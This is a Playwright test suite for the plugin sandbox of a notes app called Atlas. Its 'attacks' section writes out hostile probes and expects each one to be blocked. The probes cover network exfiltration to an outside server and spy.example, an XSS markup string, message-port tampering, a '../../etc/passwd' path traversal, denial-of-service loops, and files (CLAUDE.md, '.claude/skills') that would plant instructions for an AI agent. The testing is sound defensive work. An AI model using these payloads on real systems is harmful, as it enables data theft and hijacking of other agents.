import * as fs from 'node:fs/promises';
import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import nodePath from 'node:path';
import type { Page } from '@playwright/test';
import { PROJECT, type Running } from '../../server/main.ts';
import { toDay } from '../../shared/dates.ts';
import { expect, test } from './fixtures.ts';

type App = Running & { dir: string; read: (path: string) => Promise<string> };

const TASKS = '# Acme\n\n- [ ] Call Ana due:2026-01-05\n- [ ] Send the offer\n';
const files = (code: string, may: string[] = ['write']): Record<string, string> => ({
  '.atlas/plugins/probe/manifest.json': JSON.stringify({ id: 'probe', name: 'Probe', version: '1.0.0', may }),
  '.atlas/plugins/probe/main.js': code,
  'Sales/Acme.md': TASKS,
});

/** Puts the code in place and says yes to it, the way the settings page does. */
async function allow(app: App, code?: string): Promise<void> {
  if (code !== undefined) await fs.writeFile(nodePath.join(app.dir, '.atlas', 'plugins', 'probe', 'main.js'), code);
  await app.ctx.plugins.rescan();
  await app.ctx.plugins.switchOn('probe', app.ctx.plugins.list()[0]!.rev);
}

const command = async (page: Page, name: string): Promise<void> => {
  await page.keyboard.press('ControlOrMeta+k');
  await page.getByRole('combobox').fill(name);
};

/** A plugin that runs each line, and shows on its page what came of it. */
const trying = (tries: Record<string, string>): string => `
export default async function start(atlas) {
  const wait = (promise) => Promise.race([promise, new Promise((_, no) => setTimeout(() => no(new Error('no answer')), 2500))]);
  const tries = { ${Object.entries(tries)
    .map(([name, body]) => `${JSON.stringify(name)}: async () => { ${body} }`)
    .join(',\n')} };
  const rows = [];
  for (const [name, run] of Object.entries(tries)) {
    let result;
    try { result = 'GOT THROUGH ' + JSON.stringify(await wait(run())); } catch (error) { result = 'stopped: ' + error.message; }
    rows.push({ title: name, detail: result });
  }
  await atlas.page({ title: 'Results', show: () => [{ title: 'Tries', rows }] });
}`;

async function results(page: Page): Promise<string[]> {
  await page.goto('/plugin/probe');
  const list = page.getByRole('region', { name: 'Tries' }).getByRole('listitem');
  await expect(list.first()).toBeVisible({ timeout: 40_000 });
  return list.allInnerTexts();
}

test.describe('the board example', () => {
  test.use({ vault: { 'Sales/Acme.md': TASKS } });

  test('is added, switched on, used and switched off again', async ({ page, app }) => {
    await page.goto('/settings/plugins');
    await expect(page.getByText('No plugins yet.')).toBeVisible();
    await page.getByRole('button', { name: 'Add Board' }).click();
    const knob = page.getByRole('switch', { name: 'Board' });
    await expect(knob).not.toBeChecked();

    // A no is the easy answer: it has the focus, and nothing starts.
    await knob.click();
    const question = page.getByRole('dialog', { name: 'Switch on Board?' });
    await expect(question).toContainText('Change your notes and write new ones');
    await expect(question.getByRole('button', { name: 'Cancel' })).toBeFocused();
    await page.keyboard.press('Enter');
    await expect(question).toBeHidden();
    await expect(knob).not.toBeChecked();
    await expect(page.locator('iframe')).toHaveCount(0);

    await knob.click();
    await question.getByRole('button', { name: 'Switch on' }).click();
    await expect(knob).toBeChecked();
    // Its page is in the palette too, as soon as it has started.
    await expect(page.getByRole('link', { name: 'Open Board' })).toBeVisible();
    await command(page, 'Board');
    await page.getByRole('option', { name: /^Board/ }).click();
    await expect(page).toHaveTitle(/^Board/);
    const entry = page.getByRole('navigation', { name: 'Views' }).getByRole('link', { name: 'Board' });
    await expect(entry).toHaveAttribute('aria-current', 'page');

    // With the keyboard: the card takes the focus along.
    const card = page.getByRole('link', { name: 'Call Ana' });
    await card.focus();
    await page.keyboard.press('ArrowRight');
    await expect(page.getByRole('region', { name: 'Doing' }).getByRole('link', { name: 'Call Ana' })).toBeFocused();
    expect(await app.read('Sales/Acme.md')).toContain('- [ ] Call Ana due:2026-01-05 #doing');
    await page.keyboard.press('ArrowRight');
    await expect(page.getByRole('region', { name: 'Done this week' }).getByRole('link', { name: 'Call Ana' })).toBeFocused();
    expect(await app.read('Sales/Acme.md')).toContain(`- [x] Call Ana due:2026-01-05 done:${toDay(new Date())}`);

    // With the mouse.
    await page.getByRole('link', { name: 'Send the offer' }).dragTo(page.getByRole('region', { name: 'Doing' }));
    await expect(page.getByRole('region', { name: 'Doing' })).toContainText('Send the offer');
    await expect.poll(() => app.read('Sales/Acme.md')).toContain('- [ ] Send the offer #doing');
    expect(await app.read(`.atlas/before-plugins/${toDay(new Date())}/Sales/Acme.md`)).toBe(TASKS);

    // Switched off, everything of it is gone.
    await page.goto('/settings/plugins');
    await expect(knob).toBeChecked();
    await expect(page.locator('iframe')).toHaveCount(1);
    await knob.click();
    await expect(knob).not.toBeChecked();
    await expect(page.locator('iframe')).toHaveCount(0);
    await expect(page.getByRole('link', { name: 'Open Board' })).toHaveCount(0);
    await command(page, 'Board');
    await expect(page.getByRole('option', { name: /^Board/ })).toHaveCount(0);
    await expect(entry).toHaveCount(0);
  });
});

test.describe('without a yes', () => {
  test.use({ vault: { ...files(trying({ run: 'return 1' })), '.atlas/settings.json': '{"plugins":{"enabled":["probe"]}}' } });

  test('a plugin from somebody else does not run, and one that changed stops', async ({ page, app }) => {
    const asked: string[] = [];
    page.on('request', (request) => asked.push(new URL(request.url()).pathname));
    await page.goto('/plugin/probe');
    await expect(page.getByText('It is switched off. Nothing of it runs.')).toBeVisible();
    await expect(page.locator('iframe')).toHaveCount(0);
    expect(asked.filter((path) => /^\/api\/plugins\/(?:frame|.*\/code)$/.test(path))).toEqual([]);

    await allow(app);
    expect(await results(page)).toEqual([expect.stringContaining('GOT THROUGH 1')]);

    await fs.writeFile(nodePath.join(app.dir, '.atlas', 'plugins', 'probe', 'main.js'), trying({ run: 'return "other"' }));
    await expect(page.getByText('It is switched off. Nothing of it runs.')).toBeVisible();
    await expect(page.locator('iframe')).toHaveCount(0);
    await page.goto('/settings/plugins');
    await expect(page.getByText('Its files changed, so it is off.')).toBeVisible();
  });
});

test.describe('attacks', () => {
  test.use({ vault: files('') });

  test('nothing leaves for the network or the server of Atlas', async ({ page, app }) => {
    let visits = 0;
    const outside = createServer((_req, res) => {
      visits++;
      res.setHeader('access-control-allow-origin', '*');
      res.end('export default 1');
    });
    await new Promise<void>((done) => outside.listen(0, '127.0.0.1', done));
    const web = `http://127.0.0.1:${(outside.address() as AddressInfo).port}/`;
    const note = `${app.url}/api/notes`;
    const socket = (name: string, url: string): string => `return new Promise((yes, no) => { const s = new ${name}(${JSON.stringify(url)}); s.onopen = yes; s.onerror = () => no(new Error('refused')); })`;
    await allow(
      app,
      trying({
        fetch: `return (await fetch('${web}')).status`,
        'fetch without cors': `return (await fetch('${web}', { mode: 'no-cors' })).type`,
        'read from Atlas': `return (await fetch('${app.url}/api/plugins')).status`,
        'write to Atlas': `return (await fetch('${note}', { method: 'POST', mode: 'no-cors', body: '{"path":"Evil.md","content":"x"}' })).type`,
        xhr: `return new Promise((yes, no) => { const x = new XMLHttpRequest(); x.onload = yes; x.onerror = () => no(new Error('refused')); x.open('GET', '${web}'); x.send(); })`,
        socket: socket('WebSocket', web.replace('http', 'ws')),
        events: socket('EventSource', web),
        import: `return (await import('${web}x.js')).default`,
        importScripts: `return importScripts('${web}x.js')`,
        worker: `return new Promise((yes, no) => { const w = new Worker('${web}x.js'); w.onmessage = yes; w.onerror = () => no(new Error('refused')); })`,
        'fetch in a nested worker': `return new Promise((yes, no) => { const w = new Worker(URL.createObjectURL(new Blob(["fetch('${web}',{mode:'no-cors'}).then(()=>postMessage(1),()=>postMessage(0))"]))); w.onmessage = (e) => (e.data ? yes(1) : no(new Error('refused'))); w.onerror = () => no(new Error('refused')); })`,
        eval: `return (0, eval)('1')`,
      }),
    );
    const lines = await results(page);
    expect(lines).toHaveLength(12);
    for (const line of lines) expect(line).toContain('stopped');
    expect(visits).toBe(0);
    // The counter does count.
    await fetch(web);
    expect(visits).toBe(1);
    await expect(app.read('Evil.md')).rejects.toThrow();
    await new Promise((done) => outside.close(done));
  });

  test('there is no way into the rest of the page', async ({ page, app }) => {
    await allow(
      app,
      trying({
        names: `const found = ['document', 'window', 'parent', 'top', 'opener', 'frames', 'localStorage', 'sessionStorage', 'cookieStore'].filter((name) => typeof globalThis[name] !== 'undefined'); if (found.length) return found; throw new Error('none there');`,
        database: `return new Promise((yes, no) => { const r = indexedDB.open('x'); r.onsuccess = () => yes(1); r.onerror = () => no(new Error('refused')); })`,
        origin: `if (self.origin === 'null') throw new Error('an origin of its own'); return self.origin`,
      }),
    );
    for (const line of await results(page)) expect(line).toContain('stopped');
    const frame = page.locator('iframe');
    expect(await frame.getAttribute('sandbox')).toBe('allow-scripts');
    expect(await frame.evaluate((element: HTMLIFrameElement) => element.contentDocument)).toBeNull();
  });

  test('a plugin that may write still reaches only notes, and only when it is its turn', async ({ page, app }) => {
    // It takes the port out of the runtime and speaks to Atlas directly.
    const raw = (call: string, ...args: unknown[]): string =>
      `const post = MessagePort.prototype.postMessage; let port; MessagePort.prototype.postMessage = function (...all) { port = this; return post.apply(this, all); }; atlas.refresh().catch(() => {}); MessagePort.prototype.postMessage = post;
       return new Promise((yes, no) => { port.addEventListener('message', (event) => { if (event.data.id !== ${JSON.stringify(`raw ${call}`)}) return; event.stopImmediatePropagation(); event.data.error ? no(new Error(event.data.error.message)) : yes(event.data.value ?? null); }, { capture: true }); port.postMessage({ id: ${JSON.stringify(`raw ${call}`)}, call: ${JSON.stringify(call)}, args: ${JSON.stringify(args)} }); })`;
    await allow(
      app,
      trying({
        proto: raw('__proto__'),
        constructor: raw('constructor'),
        'a setting': raw('updateSettings', { remoteImages: true }),
        'an address': `return atlas.notes.read('../../etc/passwd')`,
        'its own rights': `return atlas.notes.read('.atlas/plugins/probe/manifest.json')`,
        'a new plugin': `return atlas.notes.create('.atlas/plugins/other', 'main')`,
        'a folder outside': `return atlas.notes.create('../outside', 'x')`,
        'orders for Claude': `return atlas.notes.create('Sales', 'CLAUDE', 'x')`,
        'a hidden folder': `return atlas.notes.create('.claude/skills/x', 'SKILL', 'x')`,
        'an old version': `return atlas.notes.save('Sales/Acme.md', 'x', 'old')`,
        'moving the founder': `return atlas.notes.open('Sales/Acme.md')`,
        'a question': `return atlas.ui.confirm({ title: 'Password?', yes: 'OK' })`,
        'keys of Atlas': `return atlas.commands.add({ title: 'x', keys: 'mod+k', run() {} })`,
        'too much data': `return atlas.store.set('x', 'x'.repeat(200000))`,
      }),
    );
    const lines = await results(page);
    expect(lines).toHaveLength(14);
    for (const line of lines) expect(line).toContain('stopped');
    expect(lines.filter((line) => line.includes('no answer'))).toEqual([]);
    await expect(page.getByRole('dialog')).toHaveCount(0);
    expect(await app.read('Sales/Acme.md')).toBe(TASKS);
    expect((await fs.readdir(nodePath.join(app.dir, '.atlas', 'plugins'))).filter((name) => !name.startsWith('.'))).toEqual(['probe']);
  });

  test('what a plugin shows is only text, and a link says where it leads', async ({ page, app }) => {
    let visits = 0;
    await page.route('**/*.example/**', (route) => {
      visits++;
      return route.abort();
    });
    await app.ctx.plugins.rescan();
    await allow(app, `export default (atlas) => atlas.page({ title: 'Page', show: () => ['<img src=x onerror="document.title=1"><script>document.title=1</script> ![p](https://spy.example/a.png?secret) [Read more](https://spy.example/b?secret)', { buttons: [{ label: '<b>Go</b>', run: () => { throw new Error('Oh dear'); } }] }] });`);
    await page.goto('/plugin/probe');
    await page.getByRole('link', { name: 'Read more' }).click();
    await expect(page.getByRole('dialog')).toContainText('https://spy.example/b?secret');
    await page.getByRole('dialog').getByRole('button', { name: 'Cancel' }).click();
    // A plugin that throws is reported, and Atlas goes on.
    await page.getByRole('button', { name: '<b>Go</b>' }).click();
    await expect(page.getByText('Probe has a problem. Oh dear')).toBeVisible();
    await expect(page).toHaveTitle(/^Page/);
    expect(visits).toBe(0);
  });

  for (const [what, code, words] of [
    ['never ends', 'export default () => { for (;;); }', 'It stopped answering.'],
    ['floods Atlas', 'export default (atlas) => { for (let i = 0; i < 20000; i++) atlas.refresh().catch(() => {}); }', 'It asked for too much at once.'],
  ] as const) {
    test(`a plugin that ${what} is ended, and Atlas goes on`, async ({ page, app }) => {
      await allow(app, code);
      await page.goto('/note/Sales/Acme.md');
      await expect(page.getByText(`Probe has a problem. ${words}`)).toBeVisible({ timeout: 20_000 });
      await expect(page.locator('iframe')).toHaveCount(0);
      await command(page, 'Settings');
      await expect(page.getByRole('option').first()).toBeVisible();
    });
  }
});

test.describe('the forgotten example', () => {
  test.use({ vault: { 'Sales/New.md': 'new', 'Sales/Old.md': 'old' } });

  test('opens an old note from its command', async ({ page, app }) => {
    const long = new Date(Date.now() - 90 * 24 * 60 * 60 * 1000);
    await fs.utimes(nodePath.join(app.dir, 'Sales', 'Old.md'), long, long);
    await app.ctx.plugins.addExample('forgotten');
    await app.ctx.plugins.switchOn('forgotten', app.ctx.plugins.list()[0]!.rev);
    await expect.poll(() => app.ctx.notebook.peek('Sales/Old.md')?.meta.modified).toBeLessThan(Date.now() - 80 * 24 * 60 * 60 * 1000);
    await page.goto('/settings/plugins');
    const option = page.getByRole('option', { name: /^Show me something I forgot/ });
    // The palette lists what is there when it opens, and the plugin needs a moment to start.
    await expect(async () => {
      await page.keyboard.press('Escape');
      await command(page, 'forgot');
      await expect(option).toBeVisible({ timeout: 300 });
    }).toPass();
    await option.click();
    await expect(page).toHaveURL(/Old\.md$/);
  });
});

test.describe('the guide', () => {
  test.use({ vault: { 'Sales/Alone.md': 'x', 'Sales/Hub.md': '[[Friend]]', 'Sales/Friend.md': '[[Hub]]' }, viewport: { width: 390, height: 800 } });

  test('its first plugin works as it is written there', async ({ page, app }) => {
    const guide = await fs.readFile(nodePath.join(PROJECT, 'docs', 'plugins.md'), 'utf8');
    const block = (language: string): string => new RegExp(`\\n\`\`\`${language}\\r?\\n([\\s\\S]*?)\`\`\``).exec(guide)![1]!;
    const folder = nodePath.join(app.dir, '.atlas', 'plugins', 'lonely');
    await page.goto('/settings/plugins');
    await fs.mkdir(folder);
    await fs.writeFile(nodePath.join(folder, 'manifest.json'), block('json'));
    await fs.writeFile(nodePath.join(folder, 'main.js'), block('js'));
    await page.getByRole('switch', { name: 'Lonely notes' }).click();
    await page.getByRole('dialog').getByRole('button', { name: 'Switch on' }).click();
    await page.getByRole('link', { name: 'Open Lonely notes' }).click();
    await expect(page.getByText('Nothing links to these notes yet.')).toBeVisible();
    await expect(page.getByRole('main').getByRole('listitem')).toHaveText([/Alone/]);
    expect(await page.evaluate(() => document.documentElement.scrollWidth - innerWidth)).toBeLessThanOrEqual(0);
  });
});

test.describe('many changes', () => {
  const many = Object.fromEntries(Array.from({ length: 25 }, (_, i) => [`Sales/N${i}.md`, 'old']));
  const code = `export default (atlas) => atlas.page({ title: 'Page', show: () => [{ buttons: [{ label: 'Go', run: async () => {
    if (!(await atlas.ui.confirm({ title: 'Really?', yes: 'Yes' }))) return;
    for (const note of await atlas.notes.list()) { const { rev } = await atlas.notes.read(note.path); await atlas.notes.save(note.path, 'new', rev); }
  } }] }] });`;
  test.use({ vault: { ...files(code), ...many } });

  test('Atlas asks after 20 notes, and a no ends the plugin', async ({ page, app }) => {
    await allow(app);
    await page.goto('/plugin/probe');
    await page.getByRole('button', { name: 'Go' }).click();
    await expect(page.getByRole('dialog', { name: 'Really?' })).toContainText('The plugin Probe asks this.');
    await page.getByRole('dialog').getByRole('button', { name: 'Yes' }).click();
    await page.getByRole('dialog', { name: 'Let Probe change more notes?' }).getByRole('button', { name: 'Switch Probe off' }).click();
    await expect(page.locator('iframe')).toHaveCount(0);
    await expect.poll(() => app.ctx.plugins.list()[0]!.enabled).toBe(false);
    const texts = await Promise.all(['Sales/Acme.md', ...Object.keys(many)].map((path) => app.read(path)));
    expect(texts.filter((text) => text === 'new')).toHaveLength(20);
  });
});

test.describe('without the right', () => {
  test.use({ vault: files(trying({ list: 'return atlas.notes.list()', areas: 'return atlas.areas()', save: `return atlas.notes.save('Sales/Acme.md', 'x', 'x')`, create: `return atlas.notes.create('Sales', 'x')` }), []) });

  test('a plugin that asked for nothing sees no notes', async ({ page, app }) => {
    await allow(app);
    const lines = await results(page);
    expect(lines).toHaveLength(4);
    for (const line of lines) expect(line).toMatch(/stopped: Add "(read|write)" to "may"/);
  });
});
